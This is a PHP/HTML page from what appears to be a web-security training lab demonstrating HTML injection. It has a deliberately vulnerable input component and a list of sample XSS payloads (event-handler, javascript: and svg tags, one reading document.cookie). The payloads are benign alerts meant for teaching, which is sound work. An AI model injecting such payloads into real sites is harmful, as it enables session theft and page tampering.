<?php require "home.html" ?>

<link rel="stylesheet" href="/css/labs.css">
<script src="/js/purify.min.js"></script>
<script src="/js/functions.js"></script>
<script src="/js/html-injection.js"></script>
<script type="module" src="/components/realtime-dom.js"></script>
<script type="module" src="/components/vulnerable-input.js"></script>
<script type="module" src="/components/dynamic-navbar.js"></script>

<title>HTML Injection</title>

<dynamic-navbar></dynamic-navbar>

<section>
    <div class="example-container">
        <div class="input-panel">
            <div class="input-panel-top">
                <h1 class="panel-title">HTML Injection</h1>
                <vulnerable-input id="input-box"></vulnerable-input>
                <p class="result-text" id="html-injection-p">
                    Your name is: ...
                </p>
            </div>

            <div class="input-panel-bottom">
                <h2>Simple Payloads:</h2>
                <div id="payloads-list">
                    <p>&lt;h1&gt;Hello !&lt;/h1&gt;</p>
                    <p>&lt;img src=&quot;x&quot; onerror=&quot;alert(document.domain);&quot;&gt;</p>
                    <p>&lt;video src=x onerror=alert(document.cookie)&gt;&lt;/video&gt;</p>
                    <p>&lt;input autofocus onfocus=alert(1)&gt;</p>
                    <p>&lt;a href="javascript:alert(1)"&gt;Click me&lt;/a&gt;</p>
                    <p>&lt;details ontoggle=alert(1)&gt;Toggle me&lt;/details&gt;</p>
                    <p>&lt;style&gt;@keyframes x{}&lt;/style&gt;&lt;xss style="animation-name:x" onanimationend="alert(1)"&gt;&lt;/xss&gt;</p>
                    <p>&lt;svg/onload=alert(1)&gt;</p>
                </div>

                <div id="more-info">
                    <div><a href="https://owasp.org/www-community/attacks/xss/">More information</a></div>
                    <div><a href="https://owasp.org/www-community/attacks/xss/">More payloads</a></div>
                </div>
            </div>
        </div>

        <div class="vertical-separator"></div>

        <div class="realtime-panel">
            <h1 class="panel-title">Realtime DOM</h1>
            <realtime-dom></realtime-dom>
        </div>
    </div>
</section>

<script>
    const moreInfo = document.getElementById('more-info');
    const realtimePanel = document.querySelector('.realtime-panel');
    const inputBottom = document.querySelector('.input-panel-bottom');

    function moveLinks() {
        if (window.innerWidth <= 768) {
            realtimePanel.appendChild(moreInfo);
        } else {
            inputBottom.appendChild(moreInfo);
        }
    }

    window.addEventListener('load', moveLinks);
    window.addEventListener('resize', moveLinks);
</script>
